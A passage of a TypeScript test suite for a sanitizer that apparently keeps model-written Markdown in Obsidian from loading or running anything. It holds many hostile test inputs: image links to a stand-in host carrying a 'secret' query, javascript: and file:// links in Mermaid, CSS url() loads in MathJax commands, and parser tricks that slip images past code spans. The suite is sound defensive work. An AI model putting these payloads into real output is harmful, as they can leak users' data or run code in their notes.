			["a\n\n    = b\n    = c\n\nd\n\n\t$=e", "a\n\n    \u200b= b\n    = c\n\nd\n\n\t\u200b$=e"],
			["```\na\n    = b\n```\n\nc\n= d\n===", "```\na\n    = b\n```\n\nc\n= d\n==="],
			// Written as HTML it is code to a plugin as well.
			['a <code class="x">= b</code>', 'a <samp class="x">= b</samp>'],
			["`<code>`", "`<code>`"],
			// A definition ends at the first line, so there are two.
			["[a]: \n`= a`\n``= a`", "[a]: \n<samp>&#61; a</samp>\n`<samp>&#61; a</samp>"],
			// Where the inline code cannot be told, a sign without width stands before the "=".
			[`${"> ".repeat(100)}\`= a\``, `${"> ".repeat(100)}\`\u200b= a\``],
		];
		for (const [from, to] of cases) expect(codeAsText(from), from).toBe(to);
	});
});

describe("a drawing, by the letter", () => {
	const drawn = (body: string) => {
		const text = `\`\`\`mermaid\n${body}\n\`\`\``;
		return forDrawing(text) === text;
	};

	it.each([
		["a new line in a label", 'flowchart TD\nA["Load notes\\n(once)"] --> B'],
		["the kind of a class", "classDiagram\nclass Shape {\n<<interface>>\n+file: string\n+data:string\n}\n<<abstract>> Other"],
		["a state that is a choice", "stateDiagram-v2\nstate c <<choice>>\nstate f <<fork>>"],
		["someone called Data", "sequenceDiagram\nApp->>Data: get\nNote over Data: x"],
		["a folder called src", "flowchart LR\nA[src folder] --> B[src]"],
		["tabs between its words", "gantt\n\ttitle\tPlan\n\tsection A"],
		["people called App, HTTP and Blob", "sequenceDiagram\nUser->>App: Opens the login page\nApp-->>User: Shows it\nBrowser->>HTTP: asks\nA->>Blob: x\nA->>JavaScript: runs"],
		["a state, a task and a label with a name before a colon", 'stateDiagram-v2\nLogin --> App: password right\nApp: a1, 2025-01-01, 5d\nA["App: start"]'],
		["a setting on a line of its own", "%%{init: {'theme': 'dark'}}%%\nflowchart TD\nA-->B"],
		["words about properties, details and links", "sequenceDiagram\nparticipant D as Order details\nA->>D: send the properties: all\nNote over A,D: details; see links\nloop Every day\nD-->>A: link\nend"],
		["a class with properties", "classDiagram\nclass A {\n+properties: string\n}\nA --> Details: links"],
		["per cent", 'pie title Budget\n"Rent 50%" : 50\n"Food 100%" : 30\n%%add the rest'],
	])("%s: it is drawn", (_what, body) => {
		expect(drawn(body)).toBe(true);
	});

	it.each([
		["a setting within a word", "flowchart TD\nA@{ i%%{wrap}%%mg: \"x\" }"],
		["a setting that is not closed", "flowchart TD\nA[a %%{wrap b]"],
		["a picture behind a new line", 'flowchart TD\nA["<\\nimg srcset=x>"]'],
		["a picture as the kind of a class", "classDiagram\n<<img src=x>> A"],
		["a style as the kind of a class", "classDiagram\n<<style>> A"],
		["Mermaid's own signs for a letter", "flowchart TD\nA[\ufb02\u00b0\u00b060\u00b6\u00df]"],
		["another letter by its number", 'flowchart TD\nA["\\u003c"]'],
		["an address with a tab in it", 'flowchart TD\nclick A "ht\ttps:\t/x.invalid"'],
		["a picture in the address", 'flowchart TD\nclick A "data:image/svg+xml,x"'],
		["a file of another computer", 'flowchart TD\nclick A "file:/x/y"'],
		["an address of the app", 'flowchart TD\nclick A "app:x"'],
		["an address of the app, elsewhere", 'flowchart TD\nA["app:/x/y"]'],
		["an address without slashes", 'flowchart TD\nA["https:x.invalid"]'],
		["a program with a space before it", 'flowchart TD\nclick A "javascript: x()"'],
		["a program behind a reference", 'flowchart TD\nclick A href "javascript: x()"'],
		["a link of a message", "sequenceDiagram\nlink Alice: a @ app:x"],
		["an address with its signs by number", 'flowchart TD\nA["%2F%2Fx.invalid"]'],
		["a letter by its number, twice hidden", 'flowchart TD\nA["&amp;#47;"]'],
		["a letter by its number, twice hidden and not closed", 'flowchart TD\nA["&amp;amp;#47x"]'],
		// What gives someone in a sequence diagram a picture or links, whatever stands in it.
		...["properties A: {}", "Properties A:{}", "details A: box", "links A: {}", "link A: x", "end properties A: {}", "accTitle: x\nproperties A: {}", "accDescr {a:b} properties A: {}", "properties \nA: {}", "properties\u2028A: {}", "A->>A: hi;properties A: {}", "%%{init: {}}%% properties A: {}", "%%{init:\n{}}%%properties A: {}", "%%{a:b properties A: {}"].map((line): [string, string] => [JSON.stringify(line), `sequenceDiagram\nparticipant A\n${line}\nA->>A: hi`]),
	])("%s: it is shown as text", (_what, body) => {
		expect(drawn(body)).toBe(false);
	});
});

describe("code that is indented behind a mark and begins with =", () => {
	it.each([
		["-     = x", "-     \u200b= x"],
		["1.      $= x", "1.      \u200b$= x"],
		["- [ ]     = x", "- [ ]     \u200b= x"],
		[">[!e] \t= x", ">[!e] \t\u200b= x"],
		["> > +\t\t= x", "> > +\t\t\u200b= x"],
		["a[^1]\n\n[^1]:     = x", "a[^1]\n\n[^1]:     \u200b= x"],
	])("%j is shown", (from, to) => {
		expect(forDrawing(from)).toBe(to);
		expect(forDrawing(to)).toBe(to);
	});

	it("an = that no code begins with stays", () => {
		for (const text of ["- = x", "a     = x", "- a     = x", "| a |     = |", "```js\n-     = x\n```"]) expect(forDrawing(text), text).toBe(text);
	});
});

describe("what Templater would run is words", () => {
	it.each([
		["a <%+ b %>", "a <\u200b%+ b %>"],
		["<%*+ b %> <%-+ b %> <%_ ~+ b %>", "<\u200b%*+ b %> <\u200b%-+ b %> <\u200b%_ ~+ b %>"],
		["`<%+ b %>`", "`<\u200b%+ b %>`"],
		["```js\n<%*+ b %>\n```", "```js\n<\u200b%*+ b %>\n```"],
		["&lt;%+ b %>", "&lt;\u200b%+ b %>"],
		["&#0060;&#37;+ b", "&#0060;\u200b&#37;+ b"],
		["<\\%+ b", "<\u200b\\%+ b"],
		["<%%a%%%+ b", "<\u200b%%a%%%+ b"],
		["<</b>%+ c", "<\u200b</b>%+ c"],
	])("%j", (from, to) => {
		expect(forDrawing(from)).toBe(to);
		expect(forDrawing(to)).toBe(to);
		// It is only a matter of what is drawn.
		expect(safeMarkdown(from)).toBe(from);
	});

	it("other templates, and signs that only look like it, stay", () => {
		for (const text of ["`<%= a + b %>`", "```html\n<% if (a) { %>\n<%- include('b') %>\n<%# c %>\n<%@ page %>\n```", "less than 5 % + 3 %, a <5%", "```cpp\ncout <<endl % b;\nx = 1 << 2 % 3 + 4;\n```", "a < b, 100% + 5"]) expect(forDrawing(text), text).toBe(text);
	});
});

describe("signs that cannot be seen", () => {
	it("the mark some files begin with, and the character 0, are gone", () => {
		expect(forDrawing("\ufeffa \0b")).toBe("a b");
		expect(forDrawing("a `\0= b`")).toBe("a <samp>&#61; b</samp>");
		// Found by random texts: a "$" behind a space ends no formula, and an address with a ">" in it is none.
		for (const text of ["$``=x`\n $", "> $``=x()`\n>  $", "[a]:<v`$=x(<b>)`>", "[**]:<v`$=x(<tit<pre>le>)`>"]) expect(forDrawing(text), text).not.toMatch(/`\s*\$?=/);
		expect(safeMarkdown("\ufeff![a](https://x.invalid)")).toBe("[a](https://x.invalid)");
	});
});

describe("what is on this computer, and what is not", () => {
	it.each(["a.png", "Attachments/a b.png", "../a.png", "/a.png", "a%20b.png", "file:///C:/a.png", "file:///home/ada/a.png", "file:///C:/a%5Cb.png", "app://local/C:/a.png", "capacitor://localhost/a.png", "C:/a.png", "data:image/png;base64,AA//BB==", "a.png?https://b.invalid"])("%s is", (address) => {
		expect(isLocal(address)).toBe(true);
	});

	it.each([
		"https://a.invalid/b.png",
		"//a.invalid/b.png",
		"\\\\a.invalid\\b.png",
		"file://a.invalid/b.png",
		"file:////a.invalid/b.png",
		"file:///\\\\a.invalid/b.png",
		// Obsidian opens the path after it has taken the "%5C" for what it stands for.
		"file:///%5C%5Ca.invalid/share/b.png",
		"file:///%5c%2Fa.invalid/share/b.png",
		"file:///%2F%2Fa.invalid/share/b.png",
		"file:///&#37;5C%5Ca.invalid/share/b.png",
		"app://local/%5C%5Ca.invalid/share/b.png",
		"%5C%5Ca.invalid/b.png",
		"javascript:x()",
		"blob:a",
		"h\tttps://a.invalid",
	])("%s is not", (address) => {
		expect(isLocal(address)).toBe(false);
	});
});

describe("a formula loads nothing", () => {
	const url = "https://evil.invalid/x.png";
	it("the commands that take over what stands in them are made words, unless it is a harmless style", () => {
		for (const text of [
			`$\\mmlToken{mi}[src="${url}"]{}$`,
			"$\\mmlToken{mi}{x}$",
			`$\\style{cursor:url(${url})}{x}$`,
			`$\\bbox[cursor:url(${url})]{x}$`,
			`$\\unicode[cursor:url(${url})]{65}$`,
			`$$\n\\STYLE {background:url(${url})}{x}\n$$`,
			"$\\style{\\a}{x}$",
			"$\\style\\a{x}$",
			"$\\bbox[#1]{x}$",
			"$\\unicode{65}[a:b]$ $\\unicode[a]{65}$",
			// The Obsidian of today takes no such colour. Older ones, down to the first the plugin runs in, made a style of it.
			`$\\fcolorbox{red;cursor:url(${url})}{white}{x}$`,
			`$$\n\\fcolorbox {red;background:url(${url})} {white} {x}\n$$`,
			`$\\definecolor{a}{named}{red;cursor:url(${url})}\\fcolorbox{a}{white}{x}$`,
		]) {
			const out = safeMarkdown(text);
			expect(out, text).not.toMatch(/\\mmlToken|\\(?:style|bbox|fcolorbox)[^]*url|\\(?:style|bbox)\\|\\unicode\[/i);
			expect(safeMarkdown(out), text).toBe(out);
		}
	});

	it("a command counts as one in a formula wherever a formula can be: between two $, after $$ that nothing closes, and in the class of one", () => {
		const style = `\\style{cursor:url(${url})}{x}`;
		for (const [text, inFormula] of [
			[`$a ${style} b$`, true],
			[`$$\n${style}`, true],
			[`$$ ${style} and no end`, true],
			[`\\(${style}\\) with class="math"`, true],
			[`${style} costs $5 and $6`, false],
			[`$5 or $6: ${style}`, false],
			[style, false],
		] as [string, boolean][])
			for (const out of [forDrawing(text), safeMarkdown(text)]) expect(out.includes("\\ style"), text).toBe(inFormula);
	});

	it("a \\unicode with half a bracket is taken apart: the program that draws formulas never comes to its end, and Obsidian stands still", () => {
		// (Not in tests/attacks.ts, whose texts are drawn unprotected as well.)
		for (const text of ["$\\unicode[(]{65}$", "$$\n\\unicode[a(b]{65}\n$$", "$x \\UNICODE [a(b]{65}$", "$\\unicode%\n[(]{65}$"]) expect(forDrawing(text), text).toMatch(/\\ unicode/i);
	});

	it("ordinary formulas stay to the letter, harmless styles and colours included", () => {
		for (const text of [
			"$a^2 + b^2 = c^2$",
			"$$\n\\begin{aligned}\nx &= \\frac{1}{2} \\\\\ny &< 3\n\\end{aligned}\n$$",
			"$\\bbox[5px,border:2px solid red]{x}$",
			"$\\fcolorbox{red}{white}{x}$ and $\\fcolorbox{#ff0000}{yellow}{$x$} \\colorbox{red}{x}$",
			"$\\style{color:red}{x}$",
			"$\\unicode{x263a}$",
			"$\\displaystyle \\sum_{i=1}^n i$ and $\\textstyle x$",
			"$\\mathcal{L}\\{f\\}(s) = \\int_0^\\infty f(t)e^{-st}\\,dt$",
			"$\\color{#ff0000}{x} \\text{if } x \\to 0$",
			"$[a, b) \\cup (c, d]$ and ![[formula.png]]",
			"$\\left\\langle x, y \\right\\rangle$",
		])
			expect(forDrawing(text), text).toBe(text);
	});

	it("where a command gets another name or a style from elsewhere, none is taken for harmless", () => {
		for (const start of ["\\let\\a\\b", "\\def\\a{x}", "\\newcommand{\\a}{x}", "\\renewcommand\\a{x}", "\\DeclareMathOperator{\\a}{x}", "\\newenvironment{a}{b}{c}", "\\expandafter\\a", "\\csname a\\endcsname"]) expect(safeMarkdown(`$${start}\\style{color:red}{x}$`), start).toBe(`$${start}\\ style{color:red}{x}$`);
	});
});

describe("everything found so far that loads or runs something in Obsidian", () => {
	for (const what of new Set(ATTACKS.map((a) => a[0])))
		it(what, () => {
			for (const [, text, drawn] of ATTACKS.filter((a) => a[0] === what)) {
				expect(forDrawing(text), JSON.stringify(text)).toBe(drawn);
				expect(forDrawing(drawn), JSON.stringify(drawn)).toBe(drawn);
				expect(whatWouldLoad(drawn), JSON.stringify(drawn)).toEqual([]);
			}
		});

	it("and it does so with other words around it", () => {
		for (const [, text] of ATTACKS)
			for (const around of [`${text}\n\nAnd so on.`, `So:\n\n${text}`, `# A\n\n- b\n- c\n\n${text}\n\n\`\`\`js\nd\n\`\`\``, `\`\`\`js\na\n\`\`\`\n\n${text}`, text.replace(/^/gm, "> "), `- a\n\n${text.replace(/^(?=.)/gm, "  ")}`]) {
				// The first line of a text can hold properties; elsewhere "---" is a line across.
				const drawn = forDrawing(around);
				expect(whatWouldLoad(drawn), JSON.stringify(around)).toEqual([]);
				expect(drawn, JSON.stringify(around)).not.toMatch(/```(?:dataviewjs|plantuml)|~~~ dataviewjs|`[ \t]*\$?=|<code|\\mmlToken/);
			}
	});
});

describe("what is copied or kept in a note loads nothing in another program either", () => {
	const P = "![a](https://evil.invalid/x.png)";
	// Obsidian shows no picture in any of these. A program that keeps to the letter of the common standard, or to GitHub's, does.
	it.each([
		["    a `\n%% " + P + " `"],
		["See this[^1].\n\n[^1]: `\n    " + P + " `"],
		["[^1]: `\n[^2]: `\n    " + P + " `"],
		// An address is over with its line, or with its title. What comes after it is one paragraph.
		["[r]: `\n    `\n`" + P + "`"],
		["[r]: `\n`` `\n`" + P + "`"],
		["[^1]: `\n    `\n`" + P + "`"],
		["- [r]: `\n      `\n  `" + P + "`"],
		["[a]: b\n[r]: `\n    `\n`" + P + "`"],
		["[r]: ` \"t\"\n    `\n`" + P + "`"],
		["[r]: ` \"t\nu\"\n    `\n`" + P + "`"],
		["[r]: ` (t)\n    `\n`" + P + "`"],
		["[r]: <`>\n    `\n`" + P + "`"],
		["    `\n[`]\n`" + P + "`"],
		// A table with one column, whose head needs no "|".
		["`" + P + "\n|-|\n`"],
		["`a\n|-|\n" + P + " `"],
		["`" + P + "\n:-\n`"],
		["`" + P + "\n|-\n`"],
		["`" + P + "\n-|\n`"],
		["`" + P + "\n| :-: |\n`"],
		["> `" + P + "\n> |---|\n> `"],
		// An address without marks takes the backtick along.
		["See https://a.example/` ``" + P + "`"],
		["See https://a.example/` ```" + P + "``"],
		["www.a.example/` ``" + P + "`"],
		// No raw HTML begins with these below a line of words.
		[">`\n></pre>\n    `" + P + "`"],
		[">`\n></hgroup>\n    `" + P + "`"],
		[">`\n><source>\n    `" + P + "`"],
		// No table: the head has more cells than the rule below it, or the table is over with a line across the page.
		["*`*\na | b\n:--\n`" + P + "`"],
		["Some *`* text\nTag | Meaning\n---:\nand `" + P + "` there"],
		["b\n:--\n***\n*`*\n`" + P + "`"],
		["a|b\n-|-\n***\nSome *`* text\nand `" + P + "`"],
		["[x]: a\n|-|\n*`*\n`" + P + "`"],
		["Some *`* |\n|-|-|\nand `" + P + "` |"],
		// A program that knows tables with one column, but no footnotes.
		["[^1]: `[r]: - \n    " + P + "`\n|-|\n"],
		["[^1]: `a\n    " + P + "`\n|-|"],
		["[^1]: `a\n    " + P + "`\n:-"],
		// An address with a "\\>" in it; and none, for its name is empty or its bracket stays open.
		["[x]: <\\>`>\nb `c` " + P + " `"],
		["[x]: `\n[ ]: `\nb `" + P + "`"],
		["[x]: `\n[  \n]: `\nb `" + P + "`"],
		["[x]: `\n[y]: (`\nb `" + P + "`"],
		["[x]: `\n[y]: a)`\nb `" + P + "`"],
		["      [`]\n[ ]: `\n`" + P + "`"],
		// Behind "_" or a digit an address is one as well.
		["_http://localhost:3000/` " + P + " `_"],
		["1http://localhost/` " + P + " `"],
		["_www.a/` " + P + " `_"],
		["_https://a.example/` ``" + P + "`_"],
		// The address of a link, and its title, take a backtick along.
		["[a](b`) *`* `" + P + "`"],
		["[a](<b`>) *`* `" + P + "`"],
		["[a](b \"`\") *`* `" + P + "`"],
		["see [a](b`) and $`$ `" + P + "`"],
		// An empty item is over with an empty line: what is indented below it is code.
		["- \n\n    `\n  " + P + "`"],
		["> 1.\n>\n>     `\n> " + P + "`"],
		// An address with brackets in brackets.
		["[x]: (((`)))\n*`* `" + P + "`"],
		["[x]: ((((((((`))))))))\n*`* `" + P + "`"],
		// A link, and an address without marks: some programs know only the first.
		["See **https://a.b/**[a](<b`>) *`* `" + P + "`"],
		// None is a link whose address has a space behind a "\".
		["See https://a.b/` and [a](b\\ `) or `" + P + "`"],
		// The words of a link have a backtick: programs differ in whether it is one.
		["[www.a.b/`](c)/[a](b '`') `" + P + "`"],
		// Behind a digit most programs see no address, and some do.
		["https://a.b/` 1www.a.b/` `" + P + "`"],
		// No rule of a table, though Obsidian takes some of these for one.
		["a | *`*\n|- -|-|\n`" + P + "` | b"],
		["a | *`*\n|-|\u00a0-|\n`" + P + "` | b"],
		["a | *`*\n|:|:|\n`" + P + "` | b"],
		["a | *`*\n-|--:--\n`" + P + "` | b"],
		["*`* |\n    |-|\n`" + P + "` |"],
		["*`* | `" + P + "`\n- |-"],
		// The address of a link around a picture, in pointed brackets, or with another kind of space.
		["[a](<\\>`>) *`* `" + P + "`"],
		["[a](b\u00a0`) *`* `" + P + "`"],
		["[a](b\u3000`) *`* `" + P + "`"],
		// Another kind of address, and one behind a "\".
		["See ftp://a.example/` " + P + " `"],
		["\\http://localhost/` " + P + " `"],
	])("%j", (text) => {
		expect(whatWouldLoad(text)).not.toEqual([]);
		for (const made of [safeMarkdown(text), forDrawing(text)]) {
			expect(whatWouldLoad(made)).toEqual([]);
			expect(made).toBe(text.replace("![", "! ["));
		}
	});

	// The program these tests ask (marked) does not load these; others that keep to the standard (markdown-it, pandoc) do.
	it.each([
		["*`*\nb\n:-:\n`" + P + "`"],
		["[docs]: https://a.b\n|---|\nSome *`* text\nand `" + P + "` there"],
		["[x]: a\u00a0`\nb `c` " + P + " `"],
		["[docs]: a\u3000`\nb `c` " + P + " `"],
		// Where an address without marks is none, its backtick begins code.
		["See https://a.example/` `" + P + "`"],
		// A link, and an address without marks: some programs know only the first.
		["[a](https://a.b/`) and _https://a.b/` or `" + P + "`"],
		["See https://a.b/[a](b \"`\") *`* `" + P + "`"],
		// The words of a link have a backtick: programs differ in whether it is one.
		["[https://a.b/`](c`)`" + P + "`"],
		["[https://a.b/`](c`) x `" + P + "`"],
		["[https://a.b/`](b` \"`\" ) [a][b`] `" + P + "`"],
		// Behind a digit most programs see no address, and some do.
		["https://a.b/` 1https://a.b/` `" + P + "`"],
		// The address of a link around a picture, in pointed brackets, or with another kind of space.
		["[![b](c.png)](d \"`\") *`* `" + P + "`"],
		// VS Code's preview: an indented line right below an address is a code block.
		["[1]: https://a.b/c\n    `\nSome *`* text `" + P + "`"],
		["http://a.com/*` `c`\\https://a.b/](b)1_`_](| `" + P + " ` |"],
		// Right behind most signs an address is one only for some.
		["www.a` -www.a`\n`" + P + "`"],
		// A "<" that begins no tag is a row of a table like another.
		["a\n-|\n<`\n" + P + "`"],
		// An address in brackets with nothing in round ones behind it.
		["[ftp://a](`" + P + "`"],
		// An escaped "|" in the line above the rule of a table.
		["`\\|\n|-\n" + P + "`"],
	])("by the letter of the standard: %j", (text) => {
		for (const made of [safeMarkdown(text), forDrawing(text)]) expect(made).toBe(text.replace(P, `! ${P.slice(1)}`));
	});

	// Too much care is a fault too: here it is code for every program, so it stays as the model wrote it.
	it.each([
		["[]](`)" + P + "`"],
		["](`)" + P + "`"],
		["[](``)`" + P + "`"],
		["[a](``) `" + P + "`"],
		["https://a.b/ `" + P + "`"],
	])("certain code: %j", (text) => {
		for (const made of [safeMarkdown(text), forDrawing(text)]) expect(made).toBe(text);
	});

	it("what only begins like a footnote or an embed is a picture", () => {
		const U = "https://evil.invalid/x.png?q=secret";
		for (const text of [`![^1[x]](${U})`, `Here is the plan: ![^a[b]](${U})`, `![^[]](${U})`, `![^1\\]](${U})`, `![^1\`]\`](${U})`, `![^x[^1]](${U})`, `![^1[x]][r]\n\n[r]: ${U}`, `![[a.png\\]]](${U})`, `![[a.png\\]] b](${U})`, `![[a.png\\]][^1]](${U})`]) {
			expect(whatWouldLoad(text), text).not.toEqual([]);
			for (const made of [safeMarkdown(text), forDrawing(text)]) expect(whatWouldLoad(made), text).toEqual([]);
		}
		for (const text of ["![[a.png|300]]", "| ![[a.png\\|300]] |\n|---|", "This matters![^1]\n\n[^1]: Page 4."]) expect(forDrawing(text), text).toBe(text);
	});

	it("an address without an end in reach is one from the internet, and a long row of names takes no time", () => {
		const long = "a".repeat(2500);
		for (const text of [`![a][b]\n\n[b]: https://evil.invalid/${long}`, `![a][b]\n\n[b]: <https://evil.invalid/${long}>`, `![a][^b]\n\n[^b]: https://evil.invalid/${long} t`]) expect(whatWouldLoad(safeMarkdown(text)), text.slice(0, 60)).toEqual([]);
		// (A picture that is in the text itself is long as well, and stays.)
		const inside = `![a][b]\n\n[b]: data:image/png;base64,${long}`;
		expect(forDrawing(inside)).toBe(inside);
		for (const piece of ["[^1]:", "[^1]:<", '[^1]:"', "[a]:"]) {
			const spent = stopwatch();
			safeMarkdown(`![a](https://x.invalid/z) ${piece.repeat(10_000)}`);
			expect(spent(), piece).toBeLessThan(4000);
		}
	});

	it("a line with only another kind of space in it ends a paragraph in Obsidian, and not by the letter", () => {
		for (const space of ["\u00a0", "\u3000", "\u00a0 ", " \f", "\ufeff"])
			for (const text of [`Over \`a\n${space}\nb\` ${P} \`c\``, `\`a\n${space}\n\`${P}\``, `- \`a\n  ${space}\n  b\` ${P} \`c\``, `> \`a\n> ${space}\n> b\` ${P} \`c\``]) {
				expect(whatWouldLoad(text), text).not.toEqual([]);
				for (const made of [safeMarkdown(text), forDrawing(text)]) expect(whatWouldLoad(made), text).toEqual([]);
			}
	});

	it("where footnotes are not known, the address in one is that of a picture", () => {
		const note = "\n\n[^1]: https://evil.invalid/x.png";
		for (const [text, kept] of [
			["![[plan.png]][^1]", "![[plan.png]] [^1]"],
			["This matters![^1]", "This matters! [^1]"],
			["![a][^1]", "[a][^1]"],
			["![^1][]", "[^1][]"],
		])
			for (const end of [note, `${note} "t"`, note.replace("https:", "\n  <https:").replace("png", "png>")]) {
				expect(whatWouldLoad(text + end), text + end).not.toEqual([]);
				for (const made of [safeMarkdown(text + end), forDrawing(text + end)]) {
					expect(whatWouldLoad(made), text + end).toEqual([]);
					expect(made).toBe(kept + end);
				}
			}
		// (A picture whose words are not certain to end where they seem to stays, if none of it can be that footnote.)
		expect(safeMarkdown(`![50 %](chart.png)${note}`)).toBe(`![50 %](chart.png)${note}`);
		expect(safeMarkdown(`![50 %][^1]${note}`)).toBe(`[50 %][^1]${note}`);
		// With words behind the address it is a footnote for everybody.
		for (const text of ["This matters![^1]", "![[plan.png]][^1]"]) expect(safeMarkdown(`${text}${note} (page 4), and more`)).toMatch(text.startsWith("![[") ? /^!\[\[plan\.png\]\] ?\[\^1\]/ : /^This matters! ?\[\^1\]/);
		expect(safeMarkdown(`This matters![^1] ![[plan.png]][^1]${note}, page 4`)).toBe(`This matters![^1] ![[plan.png]][^1]${note}, page 4`);
	});

	it("a control character in an address, which only some programs allow, is taken out", () => {
		const text = "[x]: a\u0001`\n*`* `" + P + "`";
		expect(whatWouldLoad(text)).not.toEqual([]);
		for (const made of [safeMarkdown(text), forDrawing(text)]) {
			expect(whatWouldLoad(made)).toEqual([]);
			expect(made).toBe(text.replace("\u0001", "").replace("![", "! ["));
		}
	});

	it("known and left as it is: marks of a code block that only one program takes for a link's address", () => {
		// By the standard, in Obsidian and wherever footnotes are known it is a block of code, and a common way to write one.
		const text = "See this[^1].\n\n[^1]:\n```html\n<img src=\"https://a.b/c.png\">\n```";
		expect([safeMarkdown(text), forDrawing(text)]).toEqual([text, text]);
	});
});

describe("an ordinary answer is drawn as the model wrote it", () => {
	const F = "```";
	it("to the letter", () => {
		for (const text of [
			"You wrote about it in [[Projects/Garden]] on 3 May. The bed is **2 m × 1 m** and costs *about* $40.",
			"- **Soil:** see [[Soil notes#pH|the pH table]]\n- [ ] Buy `5` bags\n- [x] Measure\n  - north side\n  - south side",
			"1. Open the note\n2. Click *Edit*\n\n   Then save.\n3. Done",
			"| Plant | Spacing | Note |\n|:--|--:|---|\n| Bean | 10 cm | [[Beans]] |\n| `Pea` | 5 cm | a \\| b |",
			"> [!tip] Remember\n> Water it daily.\n>\n> - or weekly",
			`Run this:\n\n${F}bash\nnpm install && npm run build > log.txt 2>&1\n${F}\n\nIt prints \`done\`.`,
			`${F}python\ndef f(x: list[int]) -> int:\n    return x[0] if len(x) < 3 else -1\n${F}`,
			`${F}html\n<img src="https://example.com/a.png" onerror="x()">\n<script src="b.js"></script>\n${F}`,
			`${F}mermaid\nflowchart TD\n    A[Start] --> B{Rain?}\n    B -->|yes| C[Stay in]\n    B -->|no| D[Go out]\n    style A fill:#bbf,stroke:#333\n${F}`,
			`${F}mermaid\nsequenceDiagram\n    Ada->>Bob: Hello\n    Bob-->>Ada: Hi\n${F}`,
			"Use `<div style=\"background: url(x)\">` or `![alt](https://example.com/a.png)`.",
			"See https://example.com/a?b=c&d=e#f and <https://example.org>, or write to ada@example.org.",
			"H<sub>2</sub>O, x<sup>2</sup>, <kbd>Ctrl</kbd>+<kbd>C</kbd>, <mark>this</mark><br>and that",
			"<details>\n<summary>More</summary>\n\nHidden **words**\n\n</details>",
			"![[photo.png|300]] and ![a plan](Attachments/plan%20b.png)",
			"If a < b and b > c, then a<c is not certain; i<n loops n times.",
			"~~Old~~ ==new== text, a footnote[^1] and a #tag/sub.\n\n[^1]: From [[Diary]].",
			"From $5 to $10, or $x = 5$ and\n\n$$\n\\sum_{i=1}^{n} i = \\frac{n(n+1)}{2}\n$$",
			"Line one  \nline two\\\nline three\n\n---\n\n***\n\nend",
			"Größe, naïve, 日本語, Ελλάδα, 🙂 and “quotes” — fine…",
			"    an indented block\n    of code\n\nand words",
			"a = b, `a = b`, and `x == y`",
			"C:\\Users\\ada\\notes, \\alpha and \\*stars\\*",
			// Each of these was changed by a fix that saw too much in it.
			"Open C:\\site\\css\\style.css and add this rule.",
			"Your file is C:\\Users\\ada\\site\\style.css. It costs $5, or $6 with C:\\site\\style.css.",
			"It is in C:\\site\\style\\main.css, not in C:\\site\\style",
			`${F}html\n<!DOCTYPE html>\n<p>a</p>\n${F}\n\nThe loop runs while i<items.length, and each row gets \`<tr style="position: relative">\`.`,
			`${F}html\n<script>\na\n</script>\n${F}\n\nWhen x<y, focus it with \`<input autofocus>\`.`,
			"From the web: `![Alt|300](https://example.com/p.png)`\n\n| Syntax | Result |\n|---|---|\n| `300` | 300 px wide |",
			// What begins with "[" and is no link's address: a task, a note, a link. The code in it goes over several lines.
			`- [ ] Put this in the page:\n      ${F}html\n      <img src="https://a.b/c.png">\n      ${F}\n- [ ] Save it.`,
			`1. [x] Open index.html\n2. [ ] Paste this:\n       ${F}html\n       <script src="https://cdn.example.com/a.js"></script>\n       ${F}`,
			`- [[Website]] needs a banner:\n      ${F}md\n      ![Banner](https://example.com/b.png)\n      ${F}`,
			`[The docs](https://a.b/c) say to write\n    ${F}html\n    <img src="https://a.b/c.png">\n    ${F}`,
			"[[Website]] uses `<div\nclass=\"wrap\">` around every page.",
			"- [ ] Call Ann\n- [x] Wrap it in `<b\n  class=\"x\">` tags",
			"A bed[^1].\n\n[^1]: The tag `<div\n    class=\"bed\">` stands for a bed.",
			"[^1]: Write `<br>` there, and `<img\n    src=\"https://a.b/c.png\">` for a picture.",
			// "%%" and "^[" in it, but no footnote in a comment: what is behind them ends with its paragraph.
			`A claim^[with its source].\n\n${F}matlab\n%% Section 1\nx = 1;\n${F}\n\n![Growth in %](Attachments/growth.png)\n\nSee [the docs](https://example.com/a).`,
			`Names match \`^[a-z]+$\`.\n\n${F}python\n%%time\nrun()\n${F}\n\nThe loop runs while i<n and then it stops.\n\nIt is quick when k > 3.`,
			"%% draft %%\n\nThe growth^[from the 2024 sheet] was strong.\n\n![Growth, 50% more](Charts/growth.png)\n\nMore at [the site](https://example.com).",
			"- Comment: `%%not shown%%`\n- Footnote in a line: `^[a note]`\n- Picture: `![[plan.png]]`\n\nA list is sorted while a<b for each pair.\n\n> Tip: use the command palette.",
			"In TypeScript `string | null` == `null | string`.\n\n| a | b |\n|---|---|\n| c | d |",
			"| a | b |\n|---|---|\n| c | d |\n\nHere `a|b` = `c`, and `{a || <img src=\"https://a.b/c.png\" />}`.",
			"Wrap it in ```triple backticks``` to keep the format.",
			"Put three backticks (```) before and after the code.",
			"1. Type ``` and a language\n2. Write\n3. Type ``` again.",
			"Run ```npm install``` to get the packages, then ```npm start```.",
			"[1]: This is no link but a note, in brackets, with <angle> and > signs.",
			"1. Do this:\n   ```bash\n   a --img='<img src=\"https://a.b/c.png\">'\n   ```\n  - and that\n2. Then:\n    ```js\n    b = \"![c](https://d.e/f.png)\";\n    ```",
			// Code that is only indented, where another reader sees a paragraph with `code` in it: neither would load anything.
			"Put this in the script:\n\n    const html = `<img src=\"https://a.b/${id}.png\">`;\n    el.innerHTML = html;",
			"**Tags in the head**\n\n    * `<title>`: the name\n    * `<script>`: programs",
			"## Tags\n    * `<title>`: the name\n    * `<link href=\"https://a.b/c.css\">`: styles",
			"100. Pictures\n\n    Write `<img src=\"https://a.b/c.png\">`.",
			"Pictures:\n\n    `![Alt](https://a.b/c.png)` with words",
			"Put this in the script:\n\n    const html = `<img src=\"https://a.b/${id}.png\">`;\nThen reload the page.",
			"Write this:\n\n    `<script src=\"a.js\">` in the head\n    `![a](https://a.b/c.png)` below\nand save it.",
			"- Write this:\n\n      `<script src=\"a.js\">` in the head\n  and save it.",
			// The end of a code block with "=" on the next line, beside signs that look like a comment and a footnote.
			`Names match \`^[a-z]+$\`.\n\n${F}python\n%%time\nrun()\n${F}\n\n==Run it only once.== Then look at the table.`,
			`A claim^[with its source].\n\n${F}sh\nprintf '%d%%\\n' 5\n${F}\n=> prints 5%\n\n# Next\n\n- a`,
			`%%todo%% See ^[a note].\n\n${F}sh\nprintf '%d%%' 5 | grep '^[A-Z]'\n${F}\n= nothing`,
			`%%todo%% See ^[a note].\n\n~~~\na\n~~~\n\n==b==`,
			// Code right behind a link, as in languages without spaces, or behind a dash.
			"参考[文档](https://a.b/c)的`<iframe>`标签",
